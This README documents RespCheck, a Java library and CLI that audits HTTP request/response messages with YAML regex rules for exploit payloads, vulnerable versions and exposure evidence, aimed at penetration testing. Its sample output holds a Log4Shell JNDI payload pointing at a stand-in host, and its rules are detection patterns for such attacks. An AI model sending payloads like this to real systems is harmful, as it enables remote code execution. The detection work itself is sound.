# RespCheck

HTTP 请求/响应报文安全审计库。

传入请求报文和/或响应报文，按一组正则规则扫一遍，返回结构化结果。

## 安装

Maven：

```xml
<repositories>
  <repository>
    <id>jitpack.io</id>
    <url>https://jitpack.io</url>
  </repository>
</repositories>

<dependency>
  <groupId>com.github.InterTraveler</groupId>
  <artifactId>RespCheck</artifactId>
  <version>[0.1,)</version>
</dependency>
```

Gradle：

```groovy
repositories {
    mavenCentral()
    maven { url 'https://jitpack.io' }
}

dependencies {
    implementation 'com.github.InterTraveler:RespCheck:0.+'
}
```

`artifactId` 是 GitHub 仓库名（`RespCheck`，注意大小写）。

版本号用范围而非固定值，跟踪最新发布版。Maven 写成 `[0.1,)` 这样的范围，直接省略 `<version>` 是无效 POM；Gradle 用 `0.+`。固定版本时把范围换成具体 tag，如 `0.1.0`。

## 快速开始

```java
import com.intertraveler.respcheck.RespCheck;
import com.intertraveler.respcheck.ScanResult;

ScanResult result = RespCheck.scan(requestMsg, responseMsg);
System.out.println(result.toPrettyJson());
```

也可以指定外部规则，文件或目录：

```java
ScanResult result = RespCheck.scan(requestMsg, responseMsg, "rules/ext.yaml");
ScanResult result = RespCheck.scan(requestMsg, responseMsg, "rules/mine/");
```

`requestMsg` / `responseMsg` 传 `null` 表示不扫这一侧。

## 重复扫描

`RespCheck.scan()` 每次调用都会重新读取规则文件、重新编译正则。规则集越大、扫描次数越多，这部分重复加载的开销越明显，适合「改一次规则扫一次」。

同一份规则集要扫很多条报文时，先构建一个扫描器复用：

```java
import com.intertraveler.respcheck.RespScanner;
import com.intertraveler.respcheck.RespCheck;

RespScanner scanner = RespCheck.scanner();                // 只用内置规则
RespScanner scanner = RespCheck.scanner("rules/mine/");   // 内置 + 外部规则

for (每条报文) {
    ScanResult result = scanner.scan(requestMsg, responseMsg);
}
```

规则集只在构建时加载一次，之后每次扫描只做匹配。规则集越大、扫的报文越多，省下来的重复加载开销越可观。

几个约定：

- 扫描器不可变，线程安全，可以直接交给多个线程共用
- 外部规则文件在构建后被修改不会自动生效，需要重新构建扫描器；想改完立刻生效（热加载）就用 `RespCheck.scan()`

## 输出

```json
{
  "findings": [
    {
      "id": "RC-JVM-LOG4J-JNDI",
      "targets": ["response.body"],
      "match": "${jndi:ldap://evil.example/a}",
      "tags": ["cve:CVE-2021-44228", "cve:CVE-2021-45046", "cwe:CWE-917"],
      "description": "检测 ${jndi:...} 查找表达式，命中通常意味着 Log4j2 JNDI 注入可利用"
    }
  ],
  "errors": []
}
```

| 字段 | 说明 |
|---|---|
| `findings[].id` | 命中的规则 ID |
| `findings[].targets` | 命中的扫描段：`request.headers` / `request.body` / `response.headers` / `response.body` |
| `findings[].match` | 命中的文本片段，最长 500 字符 |
| `findings[].tags` | 规则标签，原样透传 |
| `findings[].description` | 规则描述，原样透传 |
| `errors[]` | 运行期问题：`stage`（`rule_load` / `rule_validate` / `rule_compile`）、`source`、`ruleId`（为空时不输出）、`message` |

一条 finding 对应一次命中。同一条规则在多处命中会产出多条 finding，内容完全相同的命中会去重（键 = `id` + `target` + `match`）。

结果按 `severity` 降序、`id` 升序、`target` 升序排列，同样的输入配同样的规则，输出顺序固定。`severity` / `category` 只存在于规则定义里，不进 finding。

库不抛异常：规则读不到、规则写错、正则编译失败，都记进 `errors`，其余规则照常扫描。

同层的两个规则文件（都是内置的，或都是外部的）出现同一个规则 id 时，后一个文件的字段会覆盖前一个的。这属于规则编写错误，加载期会记一条 `rule_validate` 错误指出是哪两个文件撞了 —— 规则文件一多，拆分时残留的旧副本很容易触发这种情况。外部规则覆盖内置规则是既定能力，不报。

## 命令行工具

给 AI agent 或脚本用的入口。构建后产出自包含 jar `target/respcheck-cli.jar`：

```bash
mvn -q package
java -jar target/respcheck-cli.jar --response resp.txt
```

| 选项 | 说明 |
|---|---|
| `-r, --request <file>` | 请求报文字文件（UTF-8） |
| `-s, --response <file>` | 响应报文字文件 |
| `--request-stdin` / `--response-stdin` | 从 stdin 读报文 |
| `--rules <path>` | 外部规则文件或目录，与内置规则合并 |

退出码：

| 码 | 含义 |
|---|---|
| 0 | 扫描完成，无命中，无规则错误 |
| 1 | 扫描完成，有命中 |
| 2 | 用法错误或输入读取失败 |
| 3 | 扫描完成，但规则加载/校验/编译有错误，结果不完整 |

CLI 在库 API 之上做了两件事：

- 对 gzip 报文自动解压（整份压缩或只压缩了 body），解压情况写在输出的 `notes` 里
- stdout 固定 UTF-8，中文规则描述不会乱码

仓库内还带了一个 MCode skill（`skills/respcheck/`），教 AI agent 按渗透测试口径使用本工具做报文审计。

## 规则格式

规则写在 YAML 里，一个文件放一组规则，按产品分组。下面是内置 `rules/log4j.yaml` 的内容：

```yaml
version: 1
rules:
  - id: RC-JVM-LOG4J-JNDI
    severity: critical
    category: injection
    description: '检测 ${jndi:...} 查找表达式，命中通常意味着 Log4j2 JNDI 注入可利用'
    tags: ["cve:CVE-2021-44228", "cve:CVE-2021-45046", "cwe:CWE-917"]
    targets: ["request.headers", "request.body", "response.headers", "response.body"]
    patterns:
      - '\$\{jndi:(?:ldap|ldaps|rmi|dns|iiop|nis|corba)://[^}\s]+'
    excludes:
      - '(?i)\b(?:waf|honeypot)[-_ ]?blocked\b'
```

| 字段 | 必填 | 说明 |
|---|---|---|
| `id` | 是 | 规则 ID，唯一 |
| `patterns` | 是 | 命中正则列表，任一命中即算命中 |
| `description` | 是 | 规则描述，原样出现在输出里 |
| `severity` | 否 | `critical` / `high` / `medium` / `low` / `info`，缺省按 `medium` 处理 |
| `category` | 否 | 分类，如 `injection` / `version` / `exposure` / `misconfig`，缺省为空 |
| `excludes` | 否 | 排除正则，默认空 |
| `targets` | 否 | 限定扫描段，缺省四个段全扫 |
| `tags` | 否 | 任意 `key:value`，如 `cve:CVE-2021-44228` |

最简规则：

```yaml
rules:
  - id: RC-MY-CUSTOM-CHECK
    description: '命中自定义特征，说明风险与排查方向'
    patterns:
      - 'my-secret-pattern'
```

写法要点：

- 正则用单引号包裹，单引号里反斜杠是字面量，不用双写
- 忽略大小写、多行等直接用 Java 内联标志 `(?i)`、`(?m)`、`(?s)`、`(?x)`，没有单独的 flags 字段
- `excludes` 是段级排除：这一段里任意位置命中任一 exclude，这条规则在这一段就不报
- `targets` 省略 = 四个段全扫

外部规则和内置规则 `id` 相同时做字段级合并，外部只写要改的字段，没写的沿用内置：

```yaml
- id: RC-JVM-LOG4J-JNDI
  patterns:
    - '\$\{jndi:(?:ldap|ldaps|rmi|dns|iiop|nis|corba|java)://[^}\s]+'
```

同一漏洞的不同检测方法：语义相同就用一条规则多个 `pattern`，语义不同就拆成两条规则，用同一个 `cve:` tag 关联。`rules/shiro.yaml` 里的 `RC-JVM-SHIRO-REMEMBERME`（指纹）和 `RC-JVM-SHIRO-DEFAULT-KEY`（默认密钥）就是后一种写法。

`examples/` 下有两份外部规则示例：`ext-rules.yaml` 演示覆盖内置规则，`internal-rules.yaml` 是一套企业内网基线。

## 内置规则

内置规则在 `src/main/resources/rules/` 下，加载器扫描该目录下所有 `*.yaml` / `*.yml`，按文件名升序合并。

规则文件按两个维度分开：产品维度（针对某个产品的一组规则）与漏洞类型维度（与产品无关的通用高危类型）。同一条规则只属于其中一个维度，一个文件只放一个维度，避免两类规则互相拖累。

| 文件 | 规则数 | 覆盖内容 |
|---|---|---|
| `rules/log4j.yaml` | 1 | `RC-JVM-LOG4J-JNDI` Log4Shell JNDI 查找表达式 |
| `rules/shiro.yaml` | 3 | `RC-JVM-SHIRO-REMEMBERME` 指纹、`RC-JVM-SHIRO-DEFAULT-KEY` 默认密钥、`RC-JVM-SHIRO-REMEMBERME-SERIALIZED` 密文 |
| `rules/apache.yaml` | 6 | Apache HTTP Server 2.4.49/2.4.50 危险版本与 `mod_status`；Tomcat Ghostcat、PUT 写入、会话持久化 |
| `rules/spring.yaml` | 8 | Spring Boot Actuator 端点暴露；Spring4Shell、Cloud Function、Gateway、Config Server 载荷 |
| `rules/middleware.yaml` | 13 | Nacos 认证绕过与默认密钥；Druid 控制台与 RCE；Jenkins 脚本控制台与 CLI；Elasticsearch 暴露与 Groovy RCE；H2 控制台暴露与 RCE；Arthas 暴露 |
| `rules/infrastructure.yaml` | 13 | Docker API 与容器逃逸、Kubernetes API 与 kubeconfig、etcd、Consul、Jolokia、Prometheus、Redis、MongoDB、Memcached、RabbitMQ 未授权暴露 |
| `rules/nginx.yaml` | 3 | Nginx `alias` 路径穿越、`stub_status` 状态页、配置文件泄露 |
| `rules/exposure.yaml` | 23 | 云厂商密钥、令牌、私钥、带口令连接串；Java 序列化流；SQL/Java/脚本报错；Swagger、`.git` 目录、`.env` 文件 |
| `rules/fastjson.yaml` | 4 | Fastjson autoType JNDI、Class 包装绕过白名单、`jar:` 协议、`dataSourceName` 外连 |
| `rules/struts2.yaml` | 6 | Struts2 S2-045/046/052/057/061/001 的 OGNL 与 XStream 注入 |
| `rules/weblogic.yaml` | 4 | WebLogic XMLDecoder 反序列化、控制台未授权访问与 `handle` 命令执行、Web 服务测试页上传 |
| `rules/app-server.yaml` | 11 | JBoss invoker 反序列化；Jetty 路径穿越；JSF ViewState；Solr DataImport/Velocity/SSRF；GeoServer Jiffle/WFS；OFBiz XML-RPC/Groovy |
| `rules/php.yaml` | 4 | PHP-CGI 查询串注入与源码泄露、`-s` 泄露、PHP 8.1 后门、PHPUnit eval-stdin |
| `rules/thinkphp.yaml` | 3 | ThinkPHP invokefunction 命令执行、多语言文件包含、SQL 注入 |
| `rules/web-framework.yaml` | 6 | Django 三处 SQL 注入；Rails 静态资源穿越与 robots 穿越；Flask/Jinja2 SSTI |
| `rules/app-platform.yaml` | 13 | Grafana 插件穿越与 `read_blob`；Confluence OGNL 与 SSRF；Kibana 脚本包含；Mongo Express；Adminer；Gitea LFS 穿越；Webmin 命令注入；Jupyter 内核 RCE；CraftCMS 对象注入；Drupal RCE；Joomla 配置泄露 |
| `rules/ssrf.yaml` | 2 | 云元数据地址探测、gopher/dict/file 协议走私 |
| `rules/injection.yaml` | 4 | 命令注入、模板注入、表达式注入、PHP filter 链 |
| `rules/deserialization.yaml` | 1 | Java 序列化流魔数与常见 gadget 类名 |
| `rules/xxe.yaml` | 2 | XXE 外部实体声明与 `/etc/passwd` 回显证据 |
| `rules/auth.yaml` | 1 | JWT `alg=none` 无签名令牌 |
| `rules/misconfig.yaml` | 2 | 会话 Cookie 缺 HttpOnly、跨域通配 + 携带凭据 |
| `rules/disclosure.yaml` | 4 | 备份源码文件、phpinfo 页、调试页、GraphQL 自省 |

上表中的规则数只是当前快照。内置规则库会随支持的产品和漏洞持续扩充，规则数量随时可能增减，请以实际加载到的规则为准，测试用例也不校验规则总数。

测试夹具 `RC-TEST-*` 放在 `src/test/resources/rules/test.yaml`，只在测试期生效，不进入发布产物。

规则 ID 形如 `RC-<产品>-<检测点>`。Log4j 和 Shiro 用 `RC-JVM-` 前缀，通用暴露用 `RC-EXPOSURE-`，跨产品的通用漏洞类型用 `RC-GENERIC-`，测试夹具用 `RC-TEST-`。

规则分三类：版本指纹、利用载荷、暴露证据。同一漏洞的不同检测方法用不同 `id` 加同一个 `cve:` tag 关联，由调用方按 tag 聚合。

命中的是**利用形态**，不是「端点存在」。打开 Kibana 的 Dev Tools、调一次 Webmin 的改密接口、访问 Spring Boot Actuator 的监控端点，这些正常运维操作都不该被报出来 —— 规则要求报文里出现真正的利用特征（命令替换符、目录穿越片段、SpEL 模板、gadget 类名）才命中。

规则集面向**渗透测试**：只收三类判定 —— 目标存在可被利用的弱点、报文里出现攻击载荷、未授权访问已经成功。「流量里有没有木马」这类防守方/取证视角的检测不在收录范围内，红队对这类命中也没有可行动性。

Fastjson、Struts2、WebLogic、PHP、ThinkPHP、Django、Rails、Flask、Grafana、Confluence、Kibana、Solr、GeoServer、OFBiz、JBoss、Jetty、JSF 等规则的检测特征，取自 [vulhub](https://github.com/vulhub/vulhub) 各漏洞目录 README 中的复现请求。

## 构建与测试

```bash
mvn -q package
mvn -q test
```

需要 JDK 8+、Maven 3.6+。依赖只有 Jackson（`jackson-databind`、`jackson-dataformat-yaml`），版本由 `jackson-bom` 统一管控。

## 已知限制

1. `java.util.regex` 没有单次匹配超时，超长报文配病态正则仍可能耗时。加载时会拒绝明显的嵌套量词（`(a+)+` 这类），规则文件应来自可信来源
2. 不解码 gzip / chunked / base64，压缩报文基本不会被命中
3. 匹配基于整段文本，不做 JSON/XML 字段级定位，也不输出偏移和行号
4. 不做版本区间判定，版本类规则由正则自行约束
5. 输入是 `String`，字节流解码由调用方负责
6. finding 不带 `severity` / `category`，需要时按 `id` 回查规则文件
